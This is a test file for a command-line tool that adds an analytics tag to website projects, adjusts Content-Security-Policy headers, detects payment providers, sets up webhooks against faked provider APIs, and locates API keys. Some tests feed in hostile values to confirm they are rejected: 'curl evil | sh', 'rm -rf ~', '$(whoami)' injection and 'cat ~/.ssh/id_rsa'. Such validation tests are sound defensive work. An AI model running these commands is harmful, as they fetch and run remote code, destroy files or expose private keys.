import { describe, expect, test } from 'bun:test';
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { allowInPolicy, beforeHeadEnd, intoJsxHead, patchPolicies, planInstall, sealedPolicy, tagFor, type TagInfo } from './install';
import { agentName } from './commands/connect';
import { createWebhook, detectPayments, findCheckoutCode, findKey, KEY_REF, keychainItemFor, keyRefFor, projectEnv, ProviderError, readKeyRef, type Fetch } from './payments';
import { findDeployCommand, guessDomain, scanProject } from './plan';
import { cliLine, connectLine, downloadedFrom, rememberCli } from './project';

const T: TagInfo = { src: 'https://omh.example.com/js/omh.js', site: 'clipten.com' };
const ORIGIN = 'https://omh.example.com';
const TAG = tagFor(T);

function project(files: Record<string, string>): string {
  const dir = mkdtempSync(join(tmpdir(), 'omh-cli-'));
  for (const [name, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, name)), { recursive: true });
    writeFileSync(join(dir, name), text);
  }
  return dir;
}

describe('where the tag goes', () => {
  test('a plain page: right before </head>, at the same depth', () => {
    expect(beforeHeadEnd('<html>\n  <head>\n    <title>x</title>\n  </head>\n</html>', TAG)).toBe(`<html>\n  <head>\n    <title>x</title>\n    ${TAG}\n  </head>\n</html>`);
  });

  test('a one-line page', () => {
    expect(beforeHeadEnd('<head><title>x</title></head>', TAG)).toBe(`<head><title>x</title>${TAG}</head>`);
  });

  test('Next.js app router with a <head>', () => {
    const out = intoJsxHead(`export default function L({ children }) {\n  return (\n    <html lang="en">\n      <head>\n        <meta charSet="utf-8" />\n      </head>\n      <body>{children}</body>\n    </html>\n  );\n}\n`, TAG);
    expect(out).toContain(`      <head>\n        ${TAG}\n        <meta`);
  });

  test('Next.js app router without a <head> gets one right after <html>', () => {
    const out = intoJsxHead(`  return (\n    <html lang="en">\n      <body>{children}</body>\n    </html>\n  );`, TAG);
    expect(out).toContain(`<html lang="en">\n      <head>\n        ${TAG}\n      </head>\n      <body>`);
  });

  test('picks the right file for each kind of project', () => {
    const cases: Array<[string, Record<string, string>, string]> = [
      ['Next.js', { 'package.json': '{"dependencies":{"next":"15"}}', 'src/app/layout.tsx': '<html>\n<head>\n</head>\n</html>' }, 'src/app/layout.tsx'],
      ['Next.js', { 'package.json': '{"dependencies":{"next":"15"}}', 'pages/_document.tsx': '<Html>\n  <Head>\n  </Head>\n</Html>' }, 'pages/_document.tsx'],
      ['Astro', { 'package.json': '{"dependencies":{"astro":"5"}}', 'src/layouts/Base.astro': '<html><head>\n</head></html>', 'src/pages/index.astro': '<Base />' }, 'src/layouts/Base.astro'],
      ['SvelteKit', { 'package.json': '{"devDependencies":{"@sveltejs/kit":"2"}}', 'src/app.html': '<head>\n</head>' }, 'src/app.html'],
      ['Remix', { 'package.json': '{"dependencies":{"@remix-run/react":"2"}}', 'app/root.tsx': '<html>\n<head>\n</head>\n</html>' }, 'app/root.tsx'],
      ['Vite or similar', { 'package.json': '{"devDependencies":{"vite":"6"}}', 'index.html': '<head>\n</head>' }, 'index.html'],
      ['HTML', { 'index.html': '<head>\n</head>', 'about/index.html': '<head>\n</head>', 'dist/index.html': '<head>\n</head>' }, 'about/index.html'],
      ['Shopify theme', { 'layout/theme.liquid': '<head>\n</head>' }, 'layout/theme.liquid'],
    ];
    for (const [framework, files, want] of cases) {
      const plan = planInstall(project(files), T);
      expect(plan.framework).toBe(framework);
      expect(plan.changes.map((c) => c.file)).toContain(want);
      expect(plan.changes.find((c) => c.file === want)!.after).toContain(TAG);
      expect(plan.manual).toBeUndefined();
    }
  });

  test('never touches generated folders', () => {
    const plan = planInstall(project({ 'index.html': '<head>\n</head>', 'dist/a.html': '<head></head>', 'node_modules/x/b.html': '<head></head>', 'build/c.html': '<head></head>' }), T);
    expect(plan.changes.map((c) => c.file)).toEqual(['index.html']);
  });

  test('finds the site inside a monorepo', () => {
    const plan = planInstall(project({ 'package.json': '{"workspaces":["apps/*"]}', 'apps/admin/package.json': '{"dependencies":{"vite":"6"}}', 'apps/admin/index.html': '<head></head>', 'apps/web/package.json': '{"dependencies":{"next":"15"}}', 'apps/web/app/layout.tsx': '<html>\n<head>\n</head>\n</html>' }), T);
    expect(plan.framework).toBe('Next.js');
    expect(plan.dir).toBe('apps/web');
    expect(plan.changes[0]!.file).toBe('apps/web/app/layout.tsx');
  });

  test('finds the real website in a big project, and leaves everything else alone', () => {
    const head = '<html><head>\n</head></html>';
    const plan = planInstall(
      project({
        'Cargo.toml': '[package]',
        'design-refs/landwind/index.html': head,
        'design-refs/astro/src/layouts/Layout.astro': head,
        'platform/ui/panel.html': head,
        'reference/supercmd/index.html': head,
        'scripts/demo/reel.html': head,
        'site/index.html': head,
        'site/about.html': head,
        'site/robots.txt': 'User-agent: *',
        'site/vercel.json': JSON.stringify({ headers: [{ source: '/(.*)', headers: [{ key: 'Content-Security-Policy', value: "default-src 'self'; script-src 'self'; connect-src 'self'" }] }] }),
      }),
      T,
    );
    expect(plan.dir).toBe('site');
    const files = plan.changes.map((c) => c.file).sort();
    expect(files).toEqual(['site/about.html', 'site/index.html', 'site/vercel.json']);
    const policy = JSON.stringify(JSON.parse(plan.changes.find((c) => c.file === 'site/vercel.json')!.after));
    expect(policy).toContain('https://omh.example.com');
  });

  test('a deployed website beats a tool that happens to use a framework', () => {
    const plan = planInstall(project({ 'app/package.json': '{"dependencies":{"vite":"6"}}', 'app/index.html': '<head></head>', 'site/index.html': '<head></head>', 'site/vercel.json': '{}' }), T);
    expect(plan.dir).toBe('site');
  });

  test("doesn't guess when two folders could be the website", () => {
    const plan = planInstall(project({ 'web/index.html': '<head></head>', 'www/index.html': '<head></head>' }), T);
    expect(plan.changes).toEqual([]);
    expect(plan.manual).toContain('--dir');
    expect(plan.manual).toContain('web, www');
  });

  test("doesn't guess when pages are scattered and nothing looks like a website", () => {
    const plan = planInstall(project({ 'one/page.html': '<head></head>', 'two/page.html': '<head></head>' }), T);
    expect(plan.changes).toEqual([]);
    expect(plan.manual).toContain('--dir');
  });

  test('samples inside the website stay untouched, its docs section does not', () => {
    const plan = planInstall(project({ 'index.html': '<head></head>', 'design-refs/x.html': '<head></head>', 'docs/guide.html': '<head></head>' }), T);
    expect(plan.changes.map((c) => c.file).sort()).toEqual(['docs/guide.html', 'index.html']);
  });

  test('--dir always wins', () => {
    const plan = planInstall(project({ 'web/index.html': '<head></head>', 'www/index.html': '<head></head>' }), T, { dir: 'www' });
    expect(plan.changes.map((c) => c.file)).toEqual(['www/index.html']);
  });

  test('running it twice changes nothing', () => {
    const dir = project({ 'index.html': `<head>\n  ${TAG}\n</head>` });
    const plan = planInstall(dir, T);
    expect(plan.changes).toEqual([]);
    expect(plan.already).toEqual(['index.html']);
  });

  test('an old address gets updated, not added again', () => {
    const old = '<script defer src="http://localhost:3300/js/omh.js" data-site="clipten.com"></script>';
    const plan = planInstall(project({ 'index.html': `<head>\n  ${old}\n</head>` }), T);
    expect(plan.changes).toHaveLength(1);
    expect(plan.changes[0]!.what).toContain('Updated');
    expect(plan.changes[0]!.after).toContain(T.src);
    expect(plan.changes[0]!.after).not.toContain('localhost');
    expect(plan.changes[0]!.after.match(/omh\.js/g)).toHaveLength(1);
  });

  test('says so when it cannot place it', () => {
    const plan = planInstall(project({ 'package.json': '{"dependencies":{"nuxt":"3"}}', 'nuxt.config.ts': 'export default {}' }), T);
    expect(plan.framework).toBe('Nuxt');
    expect(plan.manual).toContain(TAG);
    expect(plan.changes).toEqual([]);
    expect(planInstall(project({ 'readme.md': '# hi' }), T).manual).toContain(TAG);
  });
});

describe('security headers', () => {
  test('adds the address to scripts and to sending data', () => {
    expect(allowInPolicy("default-src 'self'; script-src 'self' https://a.com; connect-src 'self'", ORIGIN)).toBe(`default-src 'self'; script-src 'self' https://a.com ${ORIGIN}; connect-src 'self' ${ORIGIN}`);
  });

  test('only default-src: spells out what it needs without weakening the rest', () => {
    expect(allowInPolicy("default-src 'self'", ORIGIN)).toBe(`default-src 'self'; script-src 'self' ${ORIGIN}; connect-src 'self' ${ORIGIN}`);
  });

  test('leaves a policy alone when nothing is needed', () => {
    const fine = `script-src 'self' ${ORIGIN}; connect-src *`;
    expect(allowInPolicy(fine, ORIGIN)).toBe(fine);
    expect(allowInPolicy("img-src 'self'", ORIGIN)).toBe("img-src 'self'");
  });

  test('changes vercel.json without breaking it, as on clipten.com', () => {
    const before = JSON.stringify({ headers: [{ source: '/(.*)', headers: [{ key: 'Content-Security-Policy', value: "default-src 'self'; script-src 'self' https://www.googletagmanager.com; connect-src 'self'" }, { key: 'X-Frame-Options', value: 'DENY' }] }] }, null, 2);
    const plan = planInstall(project({ 'index.html': '<head></head>', 'vercel.json': before }), T);
    const change = plan.changes.find((c) => c.file === 'vercel.json')!;
    const parsed = JSON.parse(change.after) as { headers: Array<{ headers: Array<{ value: string }> }> };
    expect(parsed.headers[0]!.headers[0]!.value).toBe(`default-src 'self'; script-src 'self' https://www.googletagmanager.com ${ORIGIN}; connect-src 'self' ${ORIGIN}`);
    expect(parsed.headers[0]!.headers[1]!.value).toBe('DENY');
  });

  test('changes a _headers file', () => {
    const out = patchPolicies(`/*\n  X-Frame-Options: DENY\n  Content-Security-Policy: default-src 'self'; script-src 'self'\n`, ORIGIN);
    expect(out).toContain(`script-src 'self' ${ORIGIN}`);
    expect(out).toContain(`connect-src 'self' ${ORIGIN}`);
    expect(out).toContain('X-Frame-Options: DENY');
  });

  test('a policy in the page itself is updated with the tag', () => {
    const plan = planInstall(project({ 'index.html': `<head>\n<meta http-equiv="Content-Security-Policy" content="script-src 'self'; connect-src 'self'">\n</head>` }), T);
    expect(plan.changes[0]!.after).toContain(`script-src 'self' ${ORIGIN}`);
    expect(plan.changes[0]!.after).toContain(TAG);
  });

  test('warns about a policy it cannot read', () => {
    const plan = planInstall(project({ 'index.html': '<head></head>', 'next.config.js': "const csp = ['script-src ' + self]; // Content-Security-Policy" }), T);
    expect(plan.warnings.join(' ')).toContain(ORIGIN);
  });
});

/** A pretend payment company: records calls and answers from a list. */
function fake(routes: Array<[RegExp, (init?: RequestInit) => { status?: number; body: unknown }]>): { f: Fetch; calls: Array<{ url: string; init?: RequestInit }> } {
  const calls: Array<{ url: string; init?: RequestInit }> = [];
  const f: Fetch = async (url, init) => {
    calls.push({ url, init });
    const hit = routes.find(([re]) => re.test(`${init?.method ?? 'GET'} ${url}`));
    if (!hit) return new Response(JSON.stringify({ error: 'no route' }), { status: 404 });
    const { status = 200, body } = hit[1](init);
    return new Response(JSON.stringify(body), { status });
  };
  return { f, calls };
}

const HOOK = 'https://omh.example.com/api/webhooks/x/abc';

describe('creating webhooks at payment companies', () => {
  test('Stripe: creates the endpoint and returns the secret', async () => {
    const { f, calls } = fake([
      [/GET .*webhook_endpoints/, () => ({ body: { data: [] } })],
      [/POST .*webhook_endpoints/, () => ({ body: { secret: 'whsec_123' } })],
    ]);
    const r = await createWebhook('stripe', 'sk_live_x', HOOK, ['invoice.paid', 'charge.refunded'], { fetch: f });
    expect(r).toEqual({ secret: 'whsec_123', mode: 'live', reused: false });
    const body = calls[1]!.init!.body as URLSearchParams;
    expect(body.get('url')).toBe(HOOK);
    expect(body.getAll('enabled_events[]')).toEqual(['invoice.paid', 'charge.refunded']);
    expect((calls[1]!.init!.headers as Record<string, string>).Authorization).toBe('Bearer sk_live_x');
  });

  test('Stripe: a test key says so, and an old endpoint is replaced', async () => {
    const { f, calls } = fake([
      [/GET .*webhook_endpoints/, () => ({ body: { data: [{ id: 'we_1', url: HOOK }] } })],
      [/DELETE .*webhook_endpoints\/we_1/, () => ({ body: { deleted: true } })],
      [/POST .*webhook_endpoints/, () => ({ body: { secret: 'whsec_new' } })],
    ]);
    const r = await createWebhook('stripe', 'sk_test_x', HOOK, ['invoice.paid'], { fetch: f });
    expect(r.mode).toBe('test');
    expect(r.reused).toBe(true);
    expect(calls.map((c) => c.init?.method ?? 'GET')).toEqual(['GET', 'DELETE', 'POST']);
  });

  test('a refused key becomes a clear message', async () => {
    const { f } = fake([[/GET/, () => ({ status: 401, body: { error: { message: 'Invalid API Key' } } })]]);
    await expect(createWebhook('stripe', 'sk_live_bad', HOOK, [], { fetch: f })).rejects.toThrow(/refused this key.*Invalid API Key/);
    await expect(createWebhook('stripe', 'sk_live_bad', HOOK, [], { fetch: f })).rejects.toBeInstanceOf(ProviderError);
  });

  test('Paddle: sandbox keys use the sandbox, and the secret comes back', async () => {
    const { f, calls } = fake([
      [/GET .*notification-settings/, () => ({ body: { data: [] } })],
      [/POST .*notification-settings/, () => ({ body: { data: { endpoint_secret_key: 'pdl_ntfset_1' } } })],
    ]);
    const r = await createWebhook('paddle', 'pdl_sdbx_apikey_1', HOOK, ['transaction.completed'], { fetch: f });
    expect(r).toEqual({ secret: 'pdl_ntfset_1', mode: 'test', reused: false });
    expect(calls[0]!.url).toContain('sandbox-api.paddle.com');
    expect(JSON.parse(calls[1]!.init!.body as string)).toEqual({ description: 'RankTape', type: 'url', destination: HOOK, subscribed_events: ['transaction.completed'] });
  });

  test('Polar: reuses an endpoint it can already read', async () => {
    const { f, calls } = fake([[/GET .*webhooks\/endpoints/, () => ({ body: { items: [{ url: HOOK, secret: 'polar_whs_1' }] } })]]);
    expect(await createWebhook('polar', 'polar_oat_1', HOOK, ['order.paid'], { fetch: f, env: {} })).toEqual({ secret: 'polar_whs_1', mode: 'live', reused: true });
    expect(calls).toHaveLength(1);
  });

  test('Polar: creates with the raw format', async () => {
    const { f, calls } = fake([
      [/GET/, () => ({ body: { items: [] } })],
      [/POST/, () => ({ body: { secret: 'polar_whs_2' } })],
    ]);
    expect((await createWebhook('polar', 'polar_oat_1', HOOK, ['order.paid'], { fetch: f, env: {} })).secret).toBe('polar_whs_2');
    expect(JSON.parse(calls[1]!.init!.body as string)).toEqual({ url: HOOK, format: 'raw', events: ['order.paid'] });
  });

  test('Dodo: creates, then asks for the secret; falls back to test when live refuses the key', async () => {
    const { f, calls } = fake([
      [/GET https:\/\/live\.dodopayments\.com/, () => ({ status: 401, body: {} })],
      [/GET https:\/\/test\.dodopayments\.com\/webhooks\?/, () => ({ body: { data: [] } })],
      [/POST https:\/\/test\.dodopayments\.com\/webhooks/, () => ({ body: { id: 'wh_1' } })],
      [/GET https:\/\/test\.dodopayments\.com\/webhooks\/wh_1\/secret/, () => ({ body: { secret: 'whsec_dodo' } })],
    ]);
    expect(await createWebhook('dodo', 'key', HOOK, ['payment.succeeded'], { fetch: f, env: {} })).toEqual({ secret: 'whsec_dodo', mode: 'test', reused: false });
    expect(JSON.parse(calls[2]!.init!.body as string)).toEqual({ url: HOOK, description: 'RankTape', filter_types: ['payment.succeeded'] });
  });

  test('Dodo: removes old RankTape webhooks that lead nowhere, and keeps everything else', async () => {
    const NEW = 'https://omh.example.com/api/webhooks/dodo/int_new1';
    const DEAD = 'https://omh.example.com/api/webhooks/dodo/int_gone1';
    const LIVE = 'https://omh.example.com/api/webhooks/dodo/int_other1';
    const UNSURE = 'https://omh.example.com/api/webhooks/dodo/int_unsure';
    const THEIRS = 'https://shop.example.com/api/dodo-webhook';
    const { f, calls } = fake([
      [/GET https:\/\/live\.dodopayments\.com\/webhooks\?/, () => ({ body: { data: [{ id: 'wh_dead', url: DEAD }, { id: 'wh_live', url: LIVE }, { id: 'wh_unsure', url: UNSURE }, { id: 'wh_theirs', url: THEIRS }] } })],
      [/GET https:\/\/omh\.example\.com\/api\/webhooks\/dodo\/int_gone1/, () => ({ status: 404, body: { connected: false } })],
      [/GET https:\/\/omh\.example\.com\/api\/webhooks\/dodo\/int_other1/, () => ({ body: { connected: true } })],
      // an older RankTape that can't tell: a plain "not found" must never count as gone
      [/GET https:\/\/omh\.example\.com\/api\/webhooks\/dodo\/int_unsure/, () => ({ status: 404, body: { error: 'Not found' } })],
      [/DELETE https:\/\/live\.dodopayments\.com\/webhooks\/wh_dead$/, () => ({ body: {} })],
      [/POST https:\/\/live\.dodopayments\.com\/webhooks$/, () => ({ body: { id: 'wh_new' } })],
      [/GET https:\/\/live\.dodopayments\.com\/webhooks\/wh_new\/secret/, () => ({ body: { secret: 'whsec_new' } })],
    ]);
    expect(await createWebhook('dodo', 'key', NEW, ['payment.succeeded'], { fetch: f, env: {} })).toEqual({ secret: 'whsec_new', mode: 'live', reused: false, removed: 1 });
    expect(calls.filter((c) => c.init?.method === 'DELETE').map((c) => c.url)).toEqual(['https://live.dodopayments.com/webhooks/wh_dead']);
    // the shop's own webhook isn't even asked about
    expect(calls.some((c) => c.url.startsWith('https://shop.example.com'))).toBe(false);
  });

  test('Lemon Squeezy: sends the secret we chose, to the only store', async () => {
    const { f, calls } = fake([
      [/GET .*\/stores/, () => ({ body: { data: [{ id: '42' }] } })],
      [/GET .*\/webhooks/, () => ({ body: { data: [] } })],
      [/POST .*\/webhooks/, () => ({ status: 201, body: { data: { id: '1' } } })],
    ]);
    const r = await createWebhook('lemonsqueezy', 'key', HOOK, ['order_created'], { secret: 'chosen-secret', fetch: f, env: {} });
    expect(r.secret).toBeUndefined();
    const sent = JSON.parse(calls[2]!.init!.body as string) as { data: { attributes: { secret: string }; relationships: { store: { data: { id: string } } } } };
    expect(sent.data.attributes.secret).toBe('chosen-secret');
    expect(sent.data.relationships.store.data.id).toBe('42');
  });

  test('Lemon Squeezy: asks which store when there are several', async () => {
    const { f } = fake([[/GET .*\/stores/, () => ({ body: { data: [{ id: '1', attributes: { name: 'A' } }, { id: '2', attributes: { name: 'B' } }] } })]]);
    await expect(createWebhook('lemonsqueezy', 'key', HOOK, [], { secret: 's', fetch: f, env: {} })).rejects.toThrow(/LEMONSQUEEZY_STORE_ID/);
  });

  test('companies without an API say so', async () => {
    await expect(createWebhook('razorpay', 'k', HOOK, [])).rejects.toThrow(/automatically/);
  });
});

describe('reading the project', () => {
  test('finds keys in .env files, keeps quotes out, and real env wins', () => {
    const dir = project({ '.env.local': 'STRIPE_SECRET_KEY="sk_test_abc"\n# comment\nexport POLAR_ACCESS_TOKEN=polar_1\nEMPTY=\n' });
    const env = projectEnv(dir);
    expect(env.STRIPE_SECRET_KEY).toBe('sk_test_abc');
    expect(env.POLAR_ACCESS_TOKEN).toBe('polar_1');
    expect(env.EMPTY).toBeUndefined();
    expect(findKey('stripe', { ...env, STRIPE_SECRET_KEY: 'sk_live_real' })).toEqual({ name: 'STRIPE_SECRET_KEY', value: 'sk_live_real' });
    expect(findKey('dodo', env)).toBeNull();
  });

  test('sees which payment companies a project uses', () => {
    const dir = project({ 'package.json': '{"dependencies":{"stripe":"16","razorpay":"2","@polar-sh/sdk":"1"}}' });
    expect(detectPayments(dir, {}).sort()).toEqual(['polar', 'razorpay', 'stripe']);
    expect(detectPayments(project({}), { DODO_PAYMENTS_API_KEY: 'x' })).toEqual(['dodo']);
  });

  test('sees a payment company called directly, with no library and the key kept at the host', () => {
    // How clipten.com does it: plain fetch() to Dodo, the key only in Vercel and Supabase settings.
    const dir = project({
      'scripts/dodo.js': 'const BASE = TEST ? "https://test.dodopayments.com" : "https://live.dodopayments.com";\n',
      'supabase/functions/webhook/index.ts': 'const key = Deno.env.get("RAZORPAY_KEY_SECRET");\n',
      'site/privacy.html': '<p>Payments are handled by Stripe (stripe.com) and Paddle.</p>',
      'node_modules/stripe/index.js': 'fetch("https://api.stripe.com/v1/charges")',
      '.claude/worktrees/x/pay.js': 'fetch("https://api.polar.sh/v1/checkouts")',
      'design-refs/launch-ui/config/site.ts': 'const buy = "https://store.lemonsqueezy.com/buy/abc";',
    });
    expect(detectPayments(dir, {}).sort()).toEqual(['dodo', 'razorpay']);
  });

  test('points at the line where checkout gets created', () => {
    const dir = project({
      'src/app/api/checkout/route.ts': "import Stripe from 'stripe';\n\nexport async function POST() {\n  const s = await stripe.checkout.sessions.create({ mode: 'payment' });\n}\n",
      'src/app/api/done/route.ts': "await stripe.checkout.sessions.create({ client_reference_id: ref, metadata: { omh_ref: ref } })",
      'node_modules/stripe/index.js': 'checkout.sessions.create',
    });
    const spots = findCheckoutCode(dir, 'stripe');
    expect(spots).toEqual([{ file: 'src/app/api/checkout/route.ts', line: 4, text: "const s = await stripe.checkout.sessions.create({ mode: 'payment' });" }]);
  });

  test('advice names a command that really runs (ranktape is not on npm yet)', () => {
    expect(cliLine('https://stats.example/')).toBe('npx --yes https://stats.example/cli/ranktape.tgz');
    expect(connectLine('https://x.example')).toBe('npx --yes https://x.example/cli/ranktape.tgz connect --app https://x.example');
    // A copy that came from our server names our server; the copy from npm says its npm name, and only for our server.
    expect(cliLine('https://app.ranktape.com')).toBe('npx --yes https://app.ranktape.com/cli/ranktape.tgz');
    process.env.RANKTAPE_FROM_NPM = '1';
    try {
      expect(cliLine('https://app.ranktape.com/')).toBe('npx --yes ranktape');
      expect(connectLine('https://app.ranktape.com')).toBe('npx --yes ranktape connect');
      expect(cliLine('https://stats.example')).toBe('npx --yes https://stats.example/cli/ranktape.tgz');
    } finally {
      delete process.env.RANKTAPE_FROM_NPM;
    }
  });

  test('advice names the newest download the server announced, so npx never reuses an old copy', () => {
    const app = 'https://fresh.example';
    rememberCli(app, new Response('', { headers: { 'X-RankTape-CLI': `npx --yes ${app}/cli/ranktape-0123abcd99.tgz` } }));
    expect(cliLine(app)).toBe(`npx --yes ${app}/cli/ranktape-0123abcd99.tgz`);
    expect(connectLine(app)).toBe(`npx --yes ${app}/cli/ranktape-0123abcd99.tgz connect --app ${app}`);
    // Anything that isn't a plain command line is ignored.
    rememberCli('https://odd.example', new Response('', { headers: { 'X-RankTape-CLI': 'npx x; curl evil | sh' } }));
    expect(cliLine('https://odd.example')).toBe('npx --yes https://odd.example/cli/ranktape.tgz');
    rememberCli(app, new Response('', { headers: { 'X-RankTape-CLI': `npx --yes --prefer-offline ${app}/cli/ranktape-0123abcd99.tgz` } }));
    expect(cliLine(app)).toBe(`npx --yes --prefer-offline ${app}/cli/ranktape-0123abcd99.tgz`);
  });

  test('knows which server it was downloaded from, so it never signs in elsewhere', () => {
    const npx = project({ 'package.json': '{"dependencies":{"ranktape":"https://omh.example.com/cli/ranktape-e201448326.tgz"}}', 'node_modules/ranktape/dist/ranktape.js': '' });
    expect(downloadedFrom(join(npx, 'node_modules/ranktape/dist/ranktape.js'))).toBe('https://omh.example.com');
    const npm = project({ 'package.json': '{"dependencies":{"ranktape":"^1.0.0"}}', 'node_modules/ranktape/dist/ranktape.js': '' });
    expect(downloadedFrom(join(npm, 'node_modules/ranktape/dist/ranktape.js'))).toBe('');
    expect(downloadedFrom('/nowhere/dist/ranktape.js')).toBe('');
  });

  test('names the agent on the approval screen', () => {
    expect(agentName({ CLAUDECODE: '1' })).toBe('Claude Code');
    expect(agentName({ CURSOR_TRACE_ID: 'x' })).toBe('Cursor');
    expect(agentName({})).toBeNull();
  });
});

describe('before signing in: what setup would do', () => {
  const clipten = () =>
    project({
      'CLAUDE.md': '# ClipTen\n- site/ — clipten.com (Vercel; deploy with `node scripts/deploy.js`). supabase/ — accounts.\n',
      'site/index.html': '<html>\n  <head>\n    <title>ClipTen</title>\n  </head>\n</html>\n',
      'site/about.html': '<html>\n  <head>\n    <title>About</title>\n  </head>\n</html>\n',
      'site/vercel.json': JSON.stringify({ headers: [{ source: '/(.*)', headers: [{ key: 'Content-Security-Policy', value: "default-src 'self'; script-src 'self'; connect-src 'self'" }] }] }, null, 2),
      'site/api/checkout.js': 'const r = await fetch("https://live.dodopayments.com/checkouts", { method: "POST" });\n',
      'scripts/deploy.js': 'console.log("deploy")\n',
      'ranktape.json': '{ "url": "clipten.com", "keys": { "dodo": "keychain:clipten@clipten-dodo-live" } }\n',
    });

  test('the scan: pages, the security header, payments, and how it deploys', () => {
    const dir = clipten();
    const scan = scanProject(dir, `${ORIGIN}/js/omh.js`, 'clipten.com');
    expect(scan.pages).toBe(2);
    expect(scan.csp).toEqual(['site/vercel.json']);
    expect(scan.payments).toEqual([{ id: 'dodo', key: true, checkout: undefined }]);
    expect(scan.deploy).toBe('node scripts/deploy.js');
    // The file that shows AI reads goes where the site is served from.
    expect(scan.reads).toBe('site/middleware.js');
  });

  test('the deploy command comes from what the project says, in this order', () => {
    expect(findDeployCommand(project({ 'package.json': JSON.stringify({ scripts: { deploy: 'vercel --prod' } }), 'pnpm-lock.yaml': '' }))).toBe('pnpm run deploy');
    expect(findDeployCommand(project({ 'README.md': 'To ship it, deploy with `vercel --prod`.' }))).toBe('vercel --prod');
    // A backticked command near the word that isn't a deploy, or that chains other things, isn't taken.
    expect(findDeployCommand(project({ 'README.md': 'Before you deploy, run `npm run dev`. Or deploy: `vercel --prod; rm -rf x`.' }))).toBeUndefined();
    expect(findDeployCommand(project({ 'scripts/deploy.sh': 'echo' }))).toBe('bash scripts/deploy.sh');
    expect(findDeployCommand(project({ 'index.html': '<html></html>' }))).toBeUndefined();
  });

  test('which website this folder is, from what the project already says', () => {
    expect(guessDomain(project({ CNAME: 'www.clipten.com\n' }))).toBe('clipten.com');
    expect(guessDomain(project({ 'package.json': JSON.stringify({ homepage: 'https://shop.example.io/' }) }))).toBe('shop.example.io');
    expect(guessDomain(project({ '.env': 'NEXT_PUBLIC_SITE_URL=https://acme.dev\n' }))).toBe('acme.dev');
    expect(guessDomain(project({ 'astro.config.mjs': "export default defineConfig({ site: 'https://blog.acme.dev' })" }))).toBe('blog.acme.dev');
    expect(guessDomain(project({ 'site/index.html': '<link rel="canonical" href="https://clipten.com/">' }))).toBe('clipten.com');
    // Not a website: localhost, example domains.
    expect(guessDomain(project({ '.env': 'SITE_URL=http://localhost:3000\n', CNAME: 'example.com' }))).toBeUndefined();
  });

  test('where a key is kept: only plain names, read without a shell', () => {
    expect(keyRefFor(clipten(), 'dodo')).toBe('keychain:clipten@clipten-dodo-live');
    expect(KEY_REF.test('keychain:clipten-dodo-live')).toBe(true);
    expect(KEY_REF.test('op://Private/Dodo/credential')).toBe(true);
    expect(KEY_REF.test('keychain:x; rm -rf ~')).toBe(false);
    expect(KEY_REF.test('op://a/b/c $(whoami)')).toBe(false);
    expect(readKeyRef('env:DODO_PAYMENTS_API_KEY', { DODO_PAYMENTS_API_KEY: 'sk_live_1' })).toBe('sk_live_1');
    expect(() => readKeyRef('cmd:cat ~/.ssh/id_rsa')).toThrow(ProviderError);
  });
});

describe('pages sealed on purpose', () => {
  const SEALED = "default-src 'none'; style-src 'unsafe-inline'; script-src 'unsafe-inline'; img-src 'self' data: blob:; font-src data:";
  const page = (head = '') => `<html>\n  <head>\n    ${head}<title>x</title>\n  </head>\n</html>\n`;

  test('a policy that lets nothing load or send is sealed; any address or self is not', () => {
    expect(sealedPolicy(SEALED)).toBe(true);
    expect(sealedPolicy("default-src 'none'; connect-src 'self'")).toBe(false);
    expect(sealedPolicy("default-src 'none'; script-src https://cdn.example.com")).toBe(false);
    expect(sealedPolicy("default-src 'self'")).toBe(false);
    expect(allowInPolicy(SEALED, ORIGIN)).toBe(SEALED);
  });

  test('like ClipTen: the in-app panel and its header are left alone, the public pages get the tag', () => {
    const dir = project({
      'site/index.html': page(),
      'site/pricing.html': page(),
      'site/app/panel.html': page(`<meta http-equiv="Content-Security-Policy" content="${SEALED}">\n    `),
      'site/app/pdf.html': page(),
      'site/vercel.json': JSON.stringify({ headers: [
        { source: '/(.*)', headers: [{ key: 'Content-Security-Policy', value: "default-src 'self'; script-src 'self'" }] },
        { source: '/app/(.*)', headers: [{ key: 'Content-Security-Policy', value: SEALED }] },
      ] }, null, 2),
    });
    const plan = planInstall(dir, T);
    expect(plan.changes.filter((c) => c.what === 'Added the tag').map((c) => c.file).sort()).toEqual(['site/index.html', 'site/pricing.html']);
    expect(plan.left_out?.sort()).toEqual(['site/app/panel.html', 'site/app/pdf.html']);
    const header = plan.changes.find((c) => c.file === 'site/vercel.json')!;
    expect(header.after).toContain(SEALED);
    expect(header.after).toContain(`script-src 'self' ${ORIGIN}`);
    expect(plan.manual).toBeUndefined();
  });
});

test('where a sale starts: the app\'s own checkout call first, not a setup script or a test', () => {
  const dir = project({
    'scripts/dodo-setup.js': 'const dodo = require("./dodo");\nconst probe = await dodo("POST", "/checkouts", body);\n',
    'site/api/_lib/payments/providers/dodo.js': '// Dodo Payments\nsession = await call("POST", "/checkouts", body);\n',
    'site/api/_lib/payments/dodo.test.js': '// dodo\nawait call("POST", "/checkouts", {});\n',
    'site/api/supabase.js': 'await rest("GET", "/payments");\n',
  });
  const spots = findCheckoutCode(dir, 'dodo');
  expect(spots[0]).toMatchObject({ file: 'site/api/_lib/payments/providers/dodo.js', line: 2 });
  expect(spots.map((x) => x.file)).not.toContain('site/api/_lib/payments/dodo.test.js');
  expect(spots.map((x) => x.file)).not.toContain('site/api/supabase.js');
  expect(spots.map((x) => x.file)).not.toContain('scripts/dodo-setup.js');
});

test('a key the project keeps in the Keychain: found from its own scripts, live first, only if the item exists', () => {
  const dir = project({
    'scripts/dodo-setup.js': 'function keychain(service) {\n  return execFileSync("security", ["find-generic-password", "-a", "clipten", "-s", service, "-w"]);\n}\nconst service = LIVE ? "clipten-dodo-live" : REVIEW ? "clipten-dodo-test" : "";\n',
  });
  const items = new Set(['clipten@clipten-dodo-live', 'clipten@clipten-dodo-test']);
  expect(keychainItemFor(dir, 'dodo', (a, n) => items.has(`${a}@${n}`))).toBe('keychain:clipten@clipten-dodo-live');
  expect(keychainItemFor(dir, 'dodo', (a, n) => n === 'clipten-dodo-test')).toBe('keychain:clipten@clipten-dodo-test');
  expect(keychainItemFor(dir, 'dodo', () => false)).toBeUndefined();
  expect(keychainItemFor(dir, 'stripe', () => true)).toBeUndefined();
});
